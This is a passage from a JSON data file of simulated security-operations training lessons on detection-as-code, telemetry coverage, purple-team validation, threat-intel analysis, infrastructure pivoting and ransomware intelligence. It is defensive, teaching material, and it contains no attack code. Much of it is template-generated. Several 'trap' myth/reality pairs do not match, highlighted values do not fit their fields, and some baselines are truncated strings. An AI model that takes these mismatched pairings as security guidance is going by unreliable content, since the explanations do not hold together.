  "tryView": {
   "view": "incidents",
   "label": "Contain container IR in Incidents"
  },
  "attck": [
   "T1611",
   "T1609"
  ]
 },
 "ddet-01": {
  "title": "Detection-as-Code: Sigma Lifecycle, Tests and CI Gates — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "rule=certutil-download owner=det-team attck=T1105\nfixtures positive=3 negative=5 backends=spl,kql ci=pass\naudit_mode=7d volume=14/day fp=2%",
  "spots": [
   {
    "field": "rule",
    "value": "T1105",
    "tone": "signal",
    "why": "Tested rule with measured rollout data."
   },
   {
    "field": "positive",
    "value": "pass",
    "tone": "pivot",
    "why": "Tested rule with measured rollout data."
   },
   {
    "field": "audit_mode",
    "value": "2%",
    "tone": "pivot",
    "why": "Tested rule with measured rollout data."
   },
   {
    "field": "baseline",
    "value": "rule=certutil-download owner=det-team at",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Fixtures: Attack event fires; admin certutil -verify does not.",
   "CI: Conversion to SPL/KQL tested, cost checked.",
   "Rollout: Audit mode 7 days, FP rate 2%, promoted."
  ],
  "baseline": "Testing: normal is positive + negative fixtures; suspicious is only attack sample.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for ddet-01 across identity, host and network planes"
  },
  "trap": {
   "myth": "Alerting day one without volume data",
   "reality": "Future telemetry changes."
  },
  "takeaway": "Detection-as-code is software engineering applied to adversary behaviour.",
  "tryView": {
   "view": "detections",
   "label": "Test Sigma rules in Detections"
  },
  "attck": [
   "T1105"
  ]
 },
 "ddet-02": {
  "title": "Telemetry Engineering: Coverage, Cost and Data Quality — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "source=process_creation volume=1.2M/day commandline_field=missing\nsource=dns volume drop 98% at 02:00 retention=30d dwell_estimate=60d",
  "spots": [
   {
    "field": "source",
    "value": "missing",
    "tone": "signal",
    "why": "Field gap, source outage and retention shortfall."
   },
   {
    "field": "source",
    "value": "60d",
    "tone": "pivot",
    "why": "Field gap, source outage and retention shortfall."
   },
   {
    "field": "baseline",
    "value": "source=process_creation volume=1.2M/day ",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Gap: Encoded-PowerShell detection blind; field mapping fixed.",
   "Quality: Ingestion anomaly alert added per source.",
   "Cost: Debug noise filtered, summary index for baselines."
  ],
  "baseline": "Coverage: normal is technique + field + retention; suspicious is tool installed.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for ddet-02 across identity, host and network planes"
  },
  "trap": {
   "myth": "Coverage claims without fields",
   "reality": "Attacker presence."
  },
  "takeaway": "Telemetry is the detection product — rules are only its interface.",
  "tryView": {
   "view": "detections",
   "label": "Audit coverage in Detections"
  },
  "attck": [
   "TA0112"
  ]
 },
 "ddet-03": {
  "title": "Efficacy: Purple-Team Validation, False-Positive Economics and Tuning — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "atomic=T1059.001 encoded powershell detected=4min queue=yes\nrule volume=11/week tp=8 fp=3 handling=12min exclusion=build-server expiry=90d",
  "spots": [
   {
    "field": "atomic",
    "value": "yes",
    "tone": "signal",
    "why": "End-to-end detection with priced false positives."
   },
   {
    "field": "volume",
    "value": "90d",
    "tone": "pivot",
    "why": "End-to-end detection with priced false positives."
   },
   {
    "field": "baseline",
    "value": "atomic=T1059.001 encoded powershell dete",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Atomic: Technique executed, alert reached queue in 4 min.",
   "Economics: FP 3/week x 12 min — acceptable for severity.",
   "Tuning: Build-server exclusion signed, 90-day expiry."
  ],
  "baseline": "Validation: normal is telemetry to queue end to end; suspicious is rule fires in siem.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for ddet-03 across identity, host and network planes"
  },
  "trap": {
   "myth": "SIEM-only validation",
   "reality": "Coverage of other techniques."
  },
  "takeaway": "Efficacy is measured in the queue, priced in analyst minutes.",
  "tryView": {
   "view": "detections",
   "label": "Review tuning metrics in Detections"
  },
  "attck": [
   "TA0005"
  ]
 },
 "dcti-03": {
  "title": "Structured Analysis: ACH, Key Assumptions and Bias Control — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "hypotheses=affiliate,state,false-flag evidence rows=14\nleast inconsistent=affiliate key assumption=telemetry completeness (medium)\ndecision=hunt+warn deadline=24h",
  "spots": [
   {
    "field": "hypotheses",
    "value": "14",
    "tone": "signal",
    "why": "Competing hypotheses scored with assumptions stated."
   },
   {
    "field": "inconsistent",
    "value": "telemetry completeness (medium)",
    "tone": "pivot",
    "why": "Competing hypotheses scored with assumptions stated."
   },
   {
    "field": "decision",
    "value": "24h",
    "tone": "pivot",
    "why": "Competing hypotheses scored with assumptions stated."
   },
   {
    "field": "baseline",
    "value": "hypotheses=affiliate,state,false-flag ev",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "ACH: Three hypotheses scored against evidence; affiliate least inconsistent.",
   "Assumptions: Telemetry completeness rated medium; gaps stated.",
   "Product: Decision brief: hunt + warn, confidence calibrated."
  ],
  "baseline": "Hypotheses: normal is competing, disconfirmation sought; suspicious is one favourite.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcti-03 across identity, host and network planes"
  },
  "trap": {
   "myth": "Confirming only the favourite hypothesis",
   "reality": "True attribution."
  },
  "takeaway": "Structured analysis makes being wrong harder and changing your mind cheaper.",
  "tryView": {
   "view": "intel",
   "label": "Compare hypotheses in Threat Intel"
  },
  "attck": [
   "TA0043"
  ]
 },
 "dcti-04": {
  "title": "Infrastructure Pivoting: Certificates, DNS History and Clustering — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "domain=payroll-verify.example cert SAN pattern=payroll-*.example issuer timing=burst\npassive dns 3 IPs in 7d ttl=60 registrant artefact=rare\nshared hosting ip also hosts 400 benign domains",
  "spots": [
   {
    "field": "domain",
    "value": "burst",
    "tone": "signal",
    "why": "Strong cert/registrant pivots, weak shared-IP pivot."
   },
   {
    "field": "ttl",
    "value": "rare",
    "tone": "pivot",
    "why": "Strong cert/registrant pivots, weak shared-IP pivot."
   },
   {
    "field": "domains",
    "value": "shared hosting ip also hosts 400 benign ",
    "tone": "pivot",
    "why": "Strong cert/registrant pivots, weak shared-IP pivot."
   },
   {
    "field": "baseline",
    "value": "domain=payroll-verify.example cert SAN p",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Pivot: Shared cert SAN pattern + registrant artefact.",
   "History: Passive DNS shows rotation across 3 IPs.",
   "Feed: Domains blocked with expiry; sightings requested."
  ],
  "baseline": "Pivots: normal is rarity-weighted; suspicious is shared ip = same actor.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcti-04 across identity, host and network planes"
  },
  "trap": {
   "myth": "Clustering on shared hosting IPs",
   "reality": "Actor identity."
  },
  "takeaway": "Infrastructure pivoting is rarity-weighted graph reasoning with feedback.",
  "tryView": {
   "view": "intel",
   "label": "Pivot infrastructure in Threat Intel"
  },
  "attck": [
   "T1583.001",
   "T1584"
  ]
 },
 "dcti-05": {
  "title": "Ransomware Ecosystem: Affiliates, Leak Sites and Negotiation Intel Ethics — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "leak site claim victim=sector-peer countdown=72h sample=unverified\naccess broker listing vpn foothold sector=finance price=listed\nencryptor brand=X affiliate TTPs match prior cluster",
  "spots": [
   {
    "field": "victim",
    "value": "unverified",
    "tone": "signal",
    "why": "Claim plus broker signal requiring verification and warning."
   },
   {
    "field": "sector",
    "value": "listed",
    "tone": "pivot",
    "why": "Claim plus broker signal requiring verification and warning."
   },
   {
    "field": "brand",
    "value": "X affiliate TTPs match prior cluster",
    "tone": "pivot",
    "why": "Claim plus broker signal requiring verification and warning."
   },
   {
    "field": "baseline",
    "value": "leak site claim victim=sector-peer count",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Verify: Sample checked via lawful channel; claim credible.",
   "Warn: Sector peers warned through ISAC, TLP respected.",
   "Controls: Edge patching + backup tests prioritised."
  ],
  "baseline": "Attribution: normal is ttp/infrastructure based; suspicious is brand based.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcti-05 across identity, host and network planes"
  },
  "trap": {
   "myth": "Equating encryptor brand with affiliate",
   "reality": "That data was truly exfiltrated."
  },
  "takeaway": "Ecosystem intelligence earns its keep by changing controls before encryption.",
  "tryView": {
   "view": "intel",
   "label": "Track actor intel in Threat Intel"
  },
  "attck": [
   "T1486",
   "T1657"
  ]
 }
}
